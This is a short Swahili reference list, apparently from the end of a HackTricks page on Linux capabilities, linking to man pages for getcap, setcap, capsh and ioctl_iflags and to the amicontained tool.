- [23] [getcap(8) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [inaojumu](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
